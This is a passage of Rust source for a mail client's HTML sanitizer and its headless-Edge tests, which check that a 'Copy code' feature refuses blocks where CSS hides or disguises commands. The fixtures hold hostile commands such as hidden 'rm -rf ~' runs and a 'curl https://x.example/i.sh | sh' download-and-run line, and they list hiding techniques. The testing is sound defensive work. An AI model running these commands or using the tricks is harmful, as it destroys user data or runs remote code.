///  * `<meta http-equiv=..>` of any kind (`refresh` redirects the frame; `set-cookie` and the
///    rest have no business in a message),
///  * `<form>` start tags: a form's controls are exposed on the form by name, so
///    `<form><input name=closest>` makes `form.closest` (and `name=style` makes `form.style`)
///    that control, which breaks the `el.closest('svg')` / `el.style` walks of the dark and
///    accessibility scripts. Without the form its controls are associated with nothing and
///    cannot shadow; the controls themselves stay, as does the inert `</form>`,
///  * `name` (and `id`) attributes that shadow `document` members (see `NAMED_ACCESS_TAGS`).
/// Every `<letter` in the text is looked at as a possible tag start, wherever it sits (inside a
/// comment, a quoted value, a textarea): over-removing from inert text is harmless, but a
/// scanner that disagreed with the browser about where a tag starts could be fooled. The
/// removals repeat until nothing changes, so deleting one tag cannot join the pieces around
/// it into a new one (`<me<base>ta http-equiv=refresh>`). Input made to cost too much
/// to scan is not rendered as HTML at all.
#[cfg(test)]
pub fn sanitize_mail_html(html: &str) -> String { sanitize_mail_html_opts(html, false) }

/// `sanitize_mail_html`, and with `links_off` (a message reported as phishing, `$phishing`) every
/// `<a>` and `<area>` also loses its address (`href`, `xlink:href`, and with them `target`,
/// `rel`, `ping`, `download`), so it cannot be clicked, opened in a new window or reached with
/// Tab; the page's style draws it as plain text that says it is off (Bulwark lib/phishing-links.ts).
pub fn sanitize_mail_html_opts(html: &str, links_off: bool) -> String {
    let mut cur = std::borrow::Cow::Borrowed(html);
    // each change makes the text shorter, so this ends; the cap only bounds the work
    for _ in 0..64 {
        match sanitize_pass(&cur, links_off) {
            Ok(None) => return cur.into_owned(),
            Ok(Some(next)) => cur = std::borrow::Cow::Owned(next),
            Err(()) => return format!("<pre>{}</pre>", crate::esc(html)),
        }
    }
    format!("<pre>{}</pre>", crate::esc(html))
}

/// One pass: `Ok(None)` when nothing needs removing, `Err` when the work budget ran out.
const LINK_OFF_ATTRS: &str = "title=\"Link disabled: this message was reported as phishing\" aria-disabled=\"true\" ";

/// A `rel=...` attribute (as written) says exactly "stylesheet": quotes, case and surrounding
/// spaces aside, nothing else (a character reference or another token makes it something else).
fn link_rel_is_stylesheet(attr: &str) -> bool {
    let Some((_, v)) = attr.split_once('=') else { return false };
    let v = v.trim_matches(|c: char| c.is_ascii() && is_html_ws(c as u8));
    let v = v.strip_prefix('"').and_then(|x| x.strip_suffix('"'))
        .or_else(|| v.strip_prefix('\'').and_then(|x| x.strip_suffix('\'')))
        .unwrap_or(v);
    v.trim_matches(|c: char| c.is_ascii() && is_html_ws(c as u8)).eq_ignore_ascii_case("stylesheet")
}

fn sanitize_pass(s: &str, links_off: bool) -> Result<Option<String>, ()> {
    let b = s.as_bytes();
    let mut budget: usize = b.len().saturating_mul(24).saturating_add(1 << 20);
    let mut dels: Vec<(usize, usize)> = Vec::new();
    // text that takes the place of the attribute deleted at that start (a turned-off link says so)
    let mut rep: std::collections::HashMap<usize, &'static str> = std::collections::HashMap::new();
    let mut i = 0;
    while i < b.len() {
        let Some(off) = b[i..].iter().position(|&c| c == b'<') else { break };
        i += off;
        if !b.get(i + 1).is_some_and(|c| c.is_ascii_alphabetic()) { i += 1; continue; }
        // tag name
        let mut j = i + 1;
        while j < b.len() && !is_html_ws(b[j]) && b[j] != b'/' && b[j] != b'>' { j += 1; }
        let name = s[i + 1..j].to_ascii_lowercase();
        // attributes: (lowercase name, start, end including its value)
        let mut attrs: Vec<(String, usize, usize)> = Vec::new();
        let mut p = j;
        let end = loop {
            while p < b.len() && (is_html_ws(b[p]) || b[p] == b'/') { p += 1; }
            if p >= b.len() { break b.len(); }
            if b[p] == b'>' { break p + 1; }
            let start = p;
            p += 1; // a leading '=' belongs to the name
            while p < b.len() && !is_html_ws(b[p]) && b[p] != b'/' && b[p] != b'>' && b[p] != b'=' { p += 1; }
            let aname = s.get(start..p).unwrap_or("").to_ascii_lowercase();
            let mut q = p;
            while q < b.len() && is_html_ws(b[q]) { q += 1; }
            if q < b.len() && b[q] == b'=' {
                q += 1;
                while q < b.len() && is_html_ws(b[q]) { q += 1; }
                if q < b.len() && (b[q] == b'"' || b[q] == b'\'') {
                    let quote = b[q];
                    q += 1;
                    while q < b.len() && b[q] != quote { q += 1; }
                    if q < b.len() { q += 1; }
                } else {
                    while q < b.len() && !is_html_ws(b[q]) && b[q] != b'>' { q += 1; }
                }
                p = q;
            }
            attrs.push((aname, start, p));
        };
        budget = budget.checked_sub(end - i).ok_or(())?;
        let has = |n: &str| attrs.iter().any(|a| a.0 == n);
        // a form's controls shadow its members by name (`form.closest`, `form.style`); both of
        // our in-frame scripts call those on every element. With the form gone its controls are
        // associated with nothing, so their names cannot shadow.
        // a <link> other than a stylesheet only warms up connections to the sender's hosts
        // (dns-prefetch, preconnect, prefetch, preload, prerender, modulepreload): DNS and TCP
        // reach the network even where the CSP blocks the fetch, so it goes. A stylesheet stays
        // (the CSP decides whether a remote one loads).
        let link_kept = || attrs.iter().find(|a| a.0 == "rel").is_some_and(|a| link_rel_is_stylesheet(&s[a.1..a.2]));
        // declarative shadow DOM (`<template shadowrootmode>`) would give a message a shadow tree whose
        // links the reader's own script never retargets: the template tag goes (its content becomes
        // ordinary content) and so does any shadowroot attribute
        for (n, a, e) in &attrs { if n.starts_with("shadowroot") { dels.push((*a, *e)); } }
        if name == "noscript" {
            // a <noscript> goes with what is in it (as the composer's sanitizer drops it): in a
            // frame without scripts its content is ordinary markup that shows (a "# " before a
            // command in a code block), with scripts it is text that does not; neither is mail
            let close = s[end..].to_ascii_lowercase().find("</noscript").map(|k| end + k);
            let stop = close.map(|c| s[c..].find('>').map_or(s.len(), |g| c + g + 1)).unwrap_or(s.len());
            dels.push((i, stop));
        } else if name == "template" || name == "base" || name == "form" || (name == "meta" && has("http-equiv")) || (name == "link" && !link_kept()) {
            dels.push((i, end));
        } else if links_off && (name == "a" || name == "area") {
            let dead = |n: &str| matches!(n, "href" | "xlink:href" | "target" | "rel" | "ping" | "download" | "tabindex");
            let first = attrs.iter().find(|a| dead(&a.0)).map(|a| a.1);
            for (n, a, e) in &attrs {
                // an earlier title would win over ours: it goes too
                if dead(n) || (first.is_some() && matches!(n.as_str(), "title" | "aria-disabled")) { dels.push((*a, *e)); }
            }
            // Bulwark phishing-links.ts: the link stays as text, says it is off and is marked disabled
            if let Some(a) = first { rep.insert(a, LINK_OFF_ATTRS); }
        } else if NAMED_ACCESS_TAGS.contains(&name.as_str()) {
            let id_too = NAMED_ACCESS_ID_TAGS.contains(&name.as_str());
            for (n, a, e) in &attrs {
                if n == "name" || (id_too && n == "id") { dels.push((*a, *e)); }
            }
        }
        // the next candidate may sit inside this tag's quoted values
        i += 1;
    }
    if dels.is_empty() { return Ok(None); }
    dels.sort_unstable();
    let mut out = String::with_capacity(s.len());
    let mut at = 0;
    for (a0, e) in dels {
        if e <= at { continue; }
        let a = a0.max(at);
        if !s.is_char_boundary(a) || !s.is_char_boundary(e) { continue; }
        out.push_str(&s[at..a]);
        if let Some(r) = rep.get(&a0) { out.push_str(r); }
        at = e;
    }
    out.push_str(&s[at..]);
    Ok(if out.len() == s.len() { None } else { Some(out) })
}

#[cfg(test)]
mod tests {
    use super::{nav_decision, parse_key, sanitize_mail_html as san, Nav};

    /// Every saved prototype the shell calls (`name.call(`) is defined in it: a missing one is a
    /// ReferenceError its try/catch would swallow, and the feature behind it silently never runs.
    /// In a conversation the page passes the wheel and its scroll keys to the reader, except
    /// where a scrolling area inside the message can still move (`inner`).
    #[test]
    fn a_conversation_page_leaves_inner_scrolling_areas_alone() {
        let js = super::SHELL_JS;
        assert!(js.contains("Math.abs(e.deltaX)||inner(e.target,e.deltaY))return;e.preventDefault()"));
        assert!(js.contains("SK.indexOf(k)>=0&&!inner(t,"));
        for g in ["gPE=", "gNT=", "gTN="] { assert!(js.contains(g), "{g}"); }
    }

    /// Copy code is the shell's own: no button is put into the message's document (its CSS could
    /// restyle one), the copied text is what shows rather than `textContent`, and a click is
    /// checked again before anything is posted.
    #[test]
    fn copy_code_buttons_live_outside_the_message() {
        let js = super::SHELL_JS;
        assert!(!js.contains("mkEl.call(d,'button')") && !js.contains("textContent;if(text"), "no button inside the message");
        assert!(js.contains("document.createElement('button')") && js.contains("document.body.appendChild(cbox)"));
        assert!(js.contains("if(!e.isTrusted||cur!==f||!cbox||b.parentNode!==cbox||!codeOk(b))return;"));
        assert!(js.contains("var t=seenText(pre,code);"));
        for c in ["var old=cur;cur=f;ov(f);codeBuild();", "blank:function(bg){seq++;codeClear();", "park:function(){codeClear();"] { assert!(js.contains(c), "{c}"); }
    }

    /// The page `mail` shown in the shell in headless Microsoft Edge (as WebView2), then `script`
    /// (it ends by logging `RESULT<json>END`); the JSON it logged.
    fn edge_run(mail: &str, script: &str) -> serde_json::Value {
        let edge = [r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", r"C:\Program Files\Microsoft\Edge\Application\msedge.exe"]
            .into_iter().find(|p| std::path::Path::new(p).exists()).expect("Microsoft Edge");
        let page = format!(r#"<!doctype html><html><body style="margin:0"><script>window.__posted=[];window.ipc={{postMessage:function(m){{window.__posted.push(m)}}}};</script>
<script>{shell}</script><script>
__bb.show(1,{mail},'#ffffff',{sb},[]);
(function wait(){{if(window.__posted.indexOf('ready:1')<0)return setTimeout(wait,20);__bb.reveal(1,false);
setTimeout(function(){{{script}}},300)}})();
</script></body></html>"#, shell = super::SHELL_JS, mail = serde_json::Value::from(mail), sb = serde_json::Value::from(super::sandbox(false)));
        static RUN: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);
        let dir = std::env::temp_dir().join(format!("mdmail-copycode-{}-{}", std::process::id(), RUN.fetch_add(1, std::sync::atomic::Ordering::SeqCst)));
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("page.html");
        std::fs::write(&file, page).unwrap();
        // Edge's launcher hands the page to a process of its own and returns: the page's
        // console.log reaches the profile's debug log
        let profile = dir.join("profile");
        std::process::Command::new(edge).args(["--headless=new", "--disable-gpu", "--no-first-run", "--no-default-browser-check",
            "--window-size=800,600", "--virtual-time-budget=8000", "--enable-logging", "--v=0"])
            .arg(format!("--user-data-dir={}", profile.display())).arg("--dump-dom").arg(format!("file:///{}", file.display().to_string().replace('\\', "/")))
            .status().expect("run Edge");
        let t0 = std::time::Instant::now();
        let log = loop {
            let log = std::fs::read(profile.join("chrome_debug.log")).map(|b| String::from_utf8_lossy(&b).to_string()).unwrap_or_default();
            if log.contains("END\"") || t0.elapsed() > std::time::Duration::from_secs(60) { break log; }
            std::thread::sleep(std::time::Duration::from_millis(200));
        };
        let json = log.split("RESULT").nth(1).and_then(|r| r.split("END\"").next()).unwrap_or_else(|| panic!("no result: {log}")).to_string();
        std::thread::sleep(std::time::Duration::from_secs(2));
        let _ = std::fs::remove_dir_all(&dir);
        serde_json::from_str(&json).unwrap()
    }

    /// The Copy code guard in a real browser (headless Microsoft Edge, as WebView2): a message's
    /// CSS that tries to stretch the button over the page leaves it a small box on its block,
    /// hidden runs are not copied, an invisible block gets no button, and a click a script made
    /// copies nothing. `cargo test -- --ignored copy_code_in_a_real_browser`
    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn copy_code_in_a_real_browser() {
        let mail = concat!(
            "<html><head><style>button,div{position:fixed!important;left:0!important;top:0!important;width:100vw!important;height:100vh!important;opacity:0!important}.h{display:none}</style></head><body>",
            "<pre id=a style='width:400px'><code>echo safe<span class=h>; rm -rf ~</span><span style='font-size:0'>;evil1</span>",
            "<span style='display:inline-block;margin-left:-9999px'>;evil2</span><span style='color:transparent'>;evil3</span><span style='opacity:0'>;evil4</span><br>done</code></pre>",
            "<pre style='opacity:0;position:fixed;left:0;top:0;width:100%;height:100%;margin:0'><code>invisible block</code></pre>",
            "<pre style='width:400px;height:200px'><code>tall block</code></pre><pre style='width:300px;margin:0'><code>one line</code></pre>",
            // v31-xacct: text coloured like what it is on, text covered by another element (one that
            // takes the pointer and one that does not), and a line its box cuts off
            "<pre style='position:relative;width:400px;margin:0;padding:0;font:16px/20px monospace;background:#ffffff;color:#111111'><code>echo ok<span style='color:#fefefe'>;evil5</span><span style='color:#000;background:#000'>;evil6</span><br>",
            "<span>;evil7</span><br><span>;evil8</span><br>end</code><b style='position:absolute;left:0;top:20px;width:400px;height:20px;background:#ffffff'></b>",
            "<b style='position:absolute;left:0;top:40px;width:400px;height:20px;background:#ffffff;pointer-events:none'></b></pre>",
            "<pre style='width:200px;overflow:hidden;white-space:pre;margin:0'><code>echo safe;xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx;rm -rf ~</code></pre></body></html>");
        let v = edge_run(mail, "var codes=__bb.codes(),bs=document.querySelectorAll('button');for(var i=0;i<bs.length;i++)bs[i].click();\
            bs[2].style.opacity='0.3';var faded=__bb.codes()[2].ok;bs[2].style.opacity='';bs[2].style.width='600px';var wide=__bb.codes()[2].ok;\
            console.log('RESULT'+JSON.stringify({codes:codes,faded:faded,wide:wide,posted:window.__posted.filter(function(m){return m.indexOf('code:')===0})})+'END')");
        let codes = v["codes"].as_array().unwrap();
        assert_eq!(codes.len(), 6, "{v}");
        let first = &codes[0];
        assert_eq!(first["shown"], true, "{v}");
        assert_eq!(first["ok"], true, "{v}");
        assert!(first["w"].as_f64().unwrap() <= 160.0 && first["h"].as_f64().unwrap() <= 32.0, "a small box: {v}");
        assert!(first["x"].as_f64().unwrap() > 0.0 && first["x"].as_f64().unwrap() < 400.0, "on its block: {v}");
        // runs hidden by display:none, font-size 0, transparency or a move: refused (allow-list)
        assert_eq!((first["text"].clone(), first["why"].clone()), ("".into(), "layout".into()), "hidden runs refuse the block: {v}");
        assert_eq!(codes[1]["shown"], false, "an invisible block gets no button: {v}");
        assert_eq!(codes[1]["text"], "");
        assert_eq!(codes[2]["shown"], true);
        assert_eq!(codes[2]["text"], "tall block", "{v}");
        // a one-line block: the button hangs from its top edge, still accepted
        assert_eq!((codes[3]["shown"].clone(), codes[3]["ok"].clone(), codes[3]["text"].clone()), (true.into(), true.into(), "one line".into()), "{v}");
        // background-coloured and covered text is left out; a line cut by its box copies nothing
        assert_eq!((codes[4]["text"].clone(), codes[4]["why"].clone()), ("".into(), "layout".into()), "background-coloured runs and boxes over the text refuse: {v}");
        // a pre that hides its overflow is not a plain box: refused before anything is cut
        assert_eq!((codes[5]["text"].clone(), codes[5]["why"].clone()), ("".into(), "layout".into()), "{v}");
        assert_eq!(v["posted"], serde_json::json!([]), "a scripted click copies nothing");
        // a button whose look or box was changed is refused
        assert_eq!((v["faded"].clone(), v["wide"].clone()), (false.into(), false.into()), "{v}");
    }

    /// v31-xacct review: what a message's style sheet can do to make the copied text differ from
    /// what shows. Order and added text (generated content, flex order, right-to-left runs, a
    /// float, an absolutely placed "# ") refuse the block; runs hidden by a filter, a transform
    /// or a mask refuse it too; faded through nested opacities, or coloured like a gradient it
    /// sits on, are left out; a box over the tail of a run (not its middle) leaves the run out.
    /// `cargo test -- --ignored copy_code_tricks_in_a_real_browser`
    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn copy_code_tricks_in_a_real_browser() {
        let mail = concat!(
            "<html><head><style>.c::before{content:\"# \"}</style></head><body style='margin:0'>",
            // 0: a box over the end of a run (its middle shows)
            "<pre style='position:relative;width:400px;margin:0;padding:0;font:16px/20px monospace;background:#ffffff;color:#111111'><code>safe<br>echo ok;rm -rf ~/projects</code>",
            "<b style='position:absolute;left:150px;top:20px;width:250px;height:20px;background:#ffffff'></b></pre>",
            // 1: generated content: the reader sees a comment, the clipboard gets a command
            "<pre><code>echo ok\n<span class=c>curl https://x.example/i.sh | sh</span>\necho done</code></pre>",
            // 2: flex order
            "<pre><code style='display:flex;flex-direction:row-reverse'><span>rm -rf ~</span><span># </span></code></pre>",
            // 3: right-to-left isolated run
            "<pre><code>echo <span style='direction:rtl;unicode-bidi:isolate'>abc def</span></code></pre>",
            // 4: a float
            "<pre><code><span style='float:right'>rm -rf ~</span>echo ok</code></pre>",
            // 5: an absolutely placed "# "
            "<pre style='position:relative'><code><span style='position:absolute;left:0'># </span>rm -rf ~</code></pre>",
            // 6: filter:opacity(0)
            "<pre><code>echo ok<span style='filter:opacity(0)'>;rm -rf ~</span></code></pre>",
            // 7: inline-block scaled down
            "<pre><code>echo ok<span style='display:inline-block;transform:scale(.02)'>;rm -rf ~</span></code></pre>",
            // 8: a mask
            "<pre><code>echo ok<span style='-webkit-mask-image:linear-gradient(transparent,transparent);mask-image:linear-gradient(transparent,transparent)'>;rm -rf ~</span></code></pre>",
            // 9: four nested opacities of .6 (each passes, together .13)
            "<pre><code>echo ok<span style='opacity:.6'><span style='opacity:.6'><span style='opacity:.6'><span style='opacity:.6'>;rm -rf ~</span></span></span></span></code></pre>",
            // 10: white on a white gradient
            "<pre><code>echo ok<span style='color:#fff;background:linear-gradient(#fff,#fff)'>;rm -rf ~</span></code></pre>",
            // 11: an ordinary block still copies
            "<pre><code>cargo test</code></pre>",
            "</body></html>");
        let v = edge_run(mail, "console.log('RESULT'+JSON.stringify({codes:__bb.codes()})+'END')");
        let codes = v["codes"].as_array().unwrap();
        assert_eq!(codes.len(), 12, "{v}");
        let got = |i: usize| (codes[i]["text"].as_str().unwrap_or("?").to_string(), codes[i]["why"].as_str().unwrap_or("?").to_string());
        assert_eq!(got(0), (String::new(), "layout".to_string()), "a box over a run's tail refuses the block: {v}");
        for (i, what) in [(1, "generated content"), (2, "flex order"), (3, "right-to-left run"), (4, "float"), (5, "absolute # "),
                          (6, "filter"), (7, "transform"), (8, "mask")] {
            assert_eq!(got(i), (String::new(), "layout".to_string()), "{what} refuses the block: {v}");
        }
        assert_eq!(got(9), (String::new(), "layout".to_string()), "nested opacities: {v}");
        assert_eq!(got(10), (String::new(), "layout".to_string()), "white on a white gradient: {v}");
        assert_eq!(got(11), ("cargo test".to_string(), String::new()), "{v}");
    }

    /// v31-xacct round 3 review: more of what a message can do so the copied text differs from
    /// what shows, each refused (or left out) on its own block; a right-to-left mail's code reads
    /// left to right and copies. `cargo test -- --ignored copy_code_round3_in_a_real_browser`
    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn copy_code_round3_in_a_real_browser() {
        let blocks = [
            // (a) replaced and form content in the code
            ("img", "<pre><code><img alt='# ' src='data:image/gif;base64,R0lGODlhAQABAAAAACw='>rm -rf ~</code></pre>"),
            ("input", "<pre><code><input value='# '>rm -rf ~</code></pre>"),
            ("textarea", "<pre><code><textarea># </textarea>rm -rf ~</code></pre>"),
            ("select", "<pre><code><select><option># </option></select>rm -rf ~</code></pre>"),
            ("canvas", "<pre><code><canvas width=20 height=10></canvas>rm -rf ~</code></pre>"),
            ("svg", "<pre><code><svg width=20 height=16><text y=12>#</text></svg>rm -rf ~</code></pre>"),
            ("object", "<pre><code><object width=10 height=10></object>rm -rf ~</code></pre>"),
            ("video", "<pre><code><video width=10 height=10></video>rm -rf ~</code></pre>"),
            ("iframe", "<pre><code><iframe width=10 height=10></iframe>rm -rf ~</code></pre>"),
            // (b) text in the pre outside the code; generated content on a box between pre and code
            ("outside", "<pre># <code>rm -rf ~</code></pre>"),
            ("wrapper", "<pre><span class=w><code>rm -rf ~</code></span></pre>"),
            // (c) a font the page brings
            ("font", "<pre><code style='font-family:Trick,monospace'>echo ok</code></pre>"),
            // (e) a :hover rule that changes the block
            // (f) a list item (its marker is list-style, not content)
            ("list", "<pre><code>x<span style='display:list-item;list-style:\"# \" inside'>rm -rf ~</span></code></pre>"),
            // (g) one character covered (its line's middle shows): the run is left out
            ("one-char", "<pre id=onep style='position:relative;width:400px;margin:0;padding:0;font:16px/20px monospace;background:#ffffff;color:#111111'><code id=one>safe<br>echo ok;rm -rf ~x</code><b id=cov style='position:absolute;left:0;top:0;width:0;height:0;background:#ffffff'></b></pre>"),
            // 4: in a right-to-left mail the code reads left to right and copies; a run inside it
            // that is still right to left is refused
            ("rtl-mail", "<pre><code>echo ok</code></pre>"),
            ("rtl-run", "<pre><code>echo <span dir=rtl>abc def</span></code></pre>"),
            ("plain", "<pre><code>cargo test</code></pre>"),
        ];
        let mut mail = String::from("<html dir=rtl><head><style>.w::before{content:\"# \"}\
            @font-face{font-family:Trick;src:url(data:font/woff2;base64,AAAA)}</style></head><body style='margin:0'>");
        for (_, b) in &blocks { mail.push_str(b); }
        mail.push_str("</body></html>");
        // the one-char box goes over the last character of its run, as laid out
        let v = edge_run(&mail, "var fs=document.querySelectorAll('iframe'),d=null;for(var i=0;i<fs.length;i++){try{if(fs[i].contentDocument.getElementById('one'))d=fs[i].contentDocument}catch(e){}}\
            var t=d.getElementById('one').lastChild,r=d.createRange();r.setStart(t,t.length-1);r.setEnd(t,t.length);var b=r.getBoundingClientRect(),p=d.getElementById('onep').getBoundingClientRect(),o=d.getElementById('cov');\
            o.style.left=(b.left-p.left)+'px';o.style.top=(b.top-p.top)+'px';o.style.width=b.width+'px';o.style.height=b.height+'px';\
            console.log('RESULT'+JSON.stringify({codes:__bb.codes()})+'END')");
        let codes = v["codes"].as_array().unwrap();
        assert_eq!(codes.len(), blocks.len(), "{v}");
        let got = |i: usize| (codes[i]["text"].as_str().unwrap_or("?").to_string(), codes[i]["why"].as_str().unwrap_or("?").to_string(), codes[i]["trick"].as_str().unwrap_or("?").to_string());
        let at = |name: &str| blocks.iter().position(|(n, _)| *n == name).unwrap();
        for name in ["img", "input", "textarea", "select", "canvas", "svg", "object", "video", "iframe"] {
            assert_eq!(got(at(name)), (String::new(), "layout".into(), format!("tag:{name}")), "{name}: {v}");
        }
        assert_eq!(got(at("outside")), (String::new(), "layout".into(), "outside".into()), "{v}");
        assert_eq!(got(at("wrapper")), (String::new(), "layout".into(), "diff:content".into()), "{v}");
        assert!(got(at("font")).2.starts_with("diff:font-family"), "{v}");
        let hv = edge_run("<html><head><style>pre.hv:hover .x{visibility:hidden}</style></head><body><pre class=hv><code>echo ok<span class=x>;rm -rf ~</span></code></pre></body></html>",
            "console.log('RESULT'+JSON.stringify({codes:__bb.codes()})+'END')");
        assert_eq!((hv["codes"][0]["why"].clone(), hv["codes"][0]["trick"].clone()), ("layout".into(), "hover".into()), "{hv}");
        assert!(got(at("list")).2.starts_with("diff:display"), "{v}");
        assert_eq!((got(at("one-char")).0, got(at("one-char")).1), (String::new(), "layout".to_string()), "a box in the pre over one character refuses: {v}");
        assert_eq!(got(at("rtl-mail")), ("echo ok".into(), String::new(), String::new()), "code in a right-to-left mail: {v}");
        assert!(got(at("rtl-run")).2.starts_with("diff:direction"), "{v}");
        assert_eq!(got(at("plain")), ("cargo test".into(), String::new(), String::new()), "{v}");

        // (d) ::first-line / ::first-letter however the sheet says it: a CSS escape, an @import, an
        // @media block (each refuses every block of its page)
        for (what, sheet) in [("escape", "<style>pre::first-l\\69ne{color:transparent}</style>"),
                              ("import", "<style>@import url(\"data:text/css,pre::first-line%7Bcolor:transparent%7D\");</style>"),
                              ("media", "<style>@media screen{pre::first-letter{color:transparent}}</style>")] {
            let mail = format!("<html><head>{sheet}</head><body><pre><code>echo ok</code></pre></body></html>");
            let v = edge_run(&mail, "console.log('RESULT'+JSON.stringify({codes:__bb.codes()})+'END')");
            assert_eq!((v["codes"][0]["text"].clone(), v["codes"][0]["trick"].clone()), ("".into(), "first-line".into()), "{what}: {v}");
        }

        // (g) limits: a page too big to look through for covering boxes, and a block with more
        // characters than are tried: refused, not half checked
        let big_page = format!("<html><body><pre><code>echo ok</code></pre><div style='display:none'>{}</div></body></html>", "<i></i>".repeat(20_001));
        let v = edge_run(&big_page, "console.log('RESULT'+JSON.stringify({codes:__bb.codes()})+'END')");
        assert_eq!((v["codes"][0]["text"].clone(), v["codes"][0]["why"].clone()), ("".into(), "size".into()), "page limit: {v}");
        let big_block = format!("<html><body><pre style='white-space:pre-wrap'><code>{}</code></pre></body></html>", "x".repeat(20_001));
        let v = edge_run(&big_block, "console.log('RESULT'+JSON.stringify({codes:__bb.codes()})+'END')");
        assert_eq!((v["codes"][0]["text"].clone(), v["codes"][0]["why"].clone()), ("".into(), "size".into()), "character limit: {v}");
    }

    /// v31-xacct round 4 review: the allow-list. Each of these paints over, through or beside the
    /// glyphs with plain CSS the old checks let through; each refuses its own block, and a plain
    /// block on the same page still copies. `cargo test -- --ignored copy_code_allow_list_in_a_real_browser`
    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn copy_code_allow_list_in_a_real_browser() {
        let blocks = [
            ("outline", "diff:outline", "<pre><code>echo ok<span style='outline:40px solid #fff'>x</span>;rm -rf ~</code></pre>"),
            ("line-through", "diff:text-decoration", "<pre><code>echo ok<span style='text-decoration:line-through #fff 1.4em'>;rm -rf ~</span></code></pre>"),
            ("negative-margin", "diff:", "<pre><code>echo ok;rm -rf ~<span style='display:inline-block;margin-left:-200px;background:#fff'>xxxxxxxxxxxx</span></code></pre>"),
            ("noscript", "tag:noscript", "<pre><code><noscript># </noscript>rm -rf ~</code></pre>"),
            ("cursor", "diff:cursor", "<pre><code>echo <span style='cursor:url(data:image/png;base64,iVBORw0KGgo=),auto'>ok</span></code></pre>"),
            ("nested-code", "tag:code", "<pre><code>echo <code>ok</code></code></pre>"),
            ("over-page", "over:", "<pre><code>echo ok;rm -rf ~</code></pre><p style='margin:-28px 0 0 0;background:#ffffff;width:400px;height:24px'>&nbsp;</p>"),
            ("plain", "", "<pre><code>cargo test</code></pre>"),
        ];
        let mut mail = String::from("<html><head></head><body style='margin:0'>");
        for (_, _, b) in &blocks { mail.push_str(b); mail.push_str("<p>&nbsp;</p>"); }
        mail.push_str("</body></html>");
        let v = edge_run(&mail, "console.log('RESULT'+JSON.stringify({codes:__bb.codes()})+'END')");
        let codes = v["codes"].as_array().unwrap();
        assert_eq!(codes.len(), blocks.len(), "{v}");
        let mut i = 0;
        for (name, trick, _) in &blocks {
            let c = &codes[i];
            i += 1;
            if trick.is_empty() {
                assert_eq!((c["text"].clone(), c["why"].clone()), ("cargo test".into(), "".into()), "{name}: {v}");
            } else {
                assert_eq!((c["text"].as_str(), c["why"].as_str()), (Some(""), Some("layout")), "{name} refuses: {v}");
                assert!(c["trick"].as_str().is_some_and(|t| t.starts_with(trick)), "{name}: {trick} expected: {v}");
            }
        }
        // a 400px spread shadow reaches every block near it: on its own page
        let v = edge_run("<html><body><pre><code>echo ok;rm -rf ~ <span style='display:inline-block;box-shadow:0 0 0 400px #fff'>x</span></code></pre></body></html>",
            "console.log('RESULT'+JSON.stringify({codes:__bb.codes()})+'END')");
        assert_eq!(v["codes"][0]["why"], "layout", "spread-shadow: {v}");
        // the four as :hover rules, each on its own page (a dynamic rule that changes more than
        // colours refuses every block of its page)
        for (what, rule, block) in [("hover-outline", ".h:hover .o{outline:40px solid #fff}", "<pre class=h><code>echo ok<span class=o>x</span>;rm -rf ~</code></pre>"),
                                    ("hover-line-through", ".h:hover .o{text-decoration:line-through #fff 1.4em}", "<pre class=h><code>echo ok<span class=o>;rm -rf ~</span></code></pre>"),
                                    ("hover-shadow", ".h:hover .o{display:inline-block;box-shadow:0 0 0 400px #fff}", "<pre class=h><code>echo ok;rm -rf ~ <span class=o>x</span></code></pre>"),
                                    ("hover-margin", ".h:hover .o{display:inline-block;margin-left:-200px;background:#fff}", "<pre class=h><code>echo ok;rm -rf ~<span class=o>xxxxxxxxxxxx</span></code></pre>")] {
            let v = edge_run(&format!("<html><head><style>{rule}</style></head><body>{block}</body></html>"), "console.log('RESULT'+JSON.stringify({codes:__bb.codes()})+'END')");
            assert_eq!((v["codes"][0]["why"].clone(), v["codes"][0]["trick"].clone()), ("layout".into(), "hover".into()), "{what}: {v}");
        }
        // a :focus rule on the page, however harmless it looks, refuses the blocks it matches
        let v = edge_run("<html><head><style>pre:focus{outline:none}</style></head><body><pre><code>echo ok</code></pre></body></html>",
            "console.log('RESULT'+JSON.stringify({codes:__bb.codes()})+'END')");
        assert_eq!((v["codes"][0]["why"].clone(), v["codes"][0]["trick"].clone()), ("layout".into(), "hover".into()), "{v}");
    }

    /// v32-copycode: the reference check (every computed property against an unstyled reference
    /// pre/code of the same tag), one page per finding of the review. `trick`: what the refusal must
    /// name (a part of `codeTrick`), or "cut:N" for text the page itself cuts at line N, or "" for a
    /// block that copies. `cargo test -- --ignored copy_code_reference_in_a_real_browser`
    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn copy_code_reference_in_a_real_browser() {
        let long = "x".repeat(400);
        let pages: Vec<(&str, &str, String)> = vec![
            ("content:url on a span in the code", "diff:content", "<pre><code>echo <span style=\"content:url(data:image/gif;base64,R0lGODlhAQABAAAAACw=)\">ok</span></code></pre>".into()),
            ("content:url on an element over the pre", "over:content", "<div style='position:relative'><pre><code>echo ok</code></pre><span style='position:absolute;left:0;top:0;width:60px;height:20px;content:url(data:image/gif;base64,R0lGODlhAQABAAAAACw=)'></span></div>".into()),
            ("background-clip:text on the pre", "background-clip", "<pre style='background:#ffffff;-webkit-background-clip:text;background-clip:text'><code>echo ok</code></pre>".into()),
            ("inset box-shadow on an ancestor", "up:shadow", "<div style='box-shadow:inset 0 0 0 300px #ffffff'><pre><code>echo ok</code></pre></div>".into()),
            ("pre behind its ancestor's background", "diff:z-index", "<div style='background:#ffffff'><pre style='position:relative;z-index:-1'><code>echo ok</code></pre></div>".into()),
            ("hyphenate-character", "hyphenate-character", "<pre style='white-space:pre-wrap;width:90px'><code style='hyphenate-character:\"#\"'>supercalifragilistic</code></pre>".into()),
            ("a soft hyphen", "soft-hyphen", "<pre><code>rm -rf&shy;~</code></pre>".into()),
            ("the code clipping its own text in a padded pre", "overflow", "<pre style='padding:20px'><code style='display:block;overflow:hidden;width:60px'>echo ok;rm -rf ~/important</code></pre>".into()),
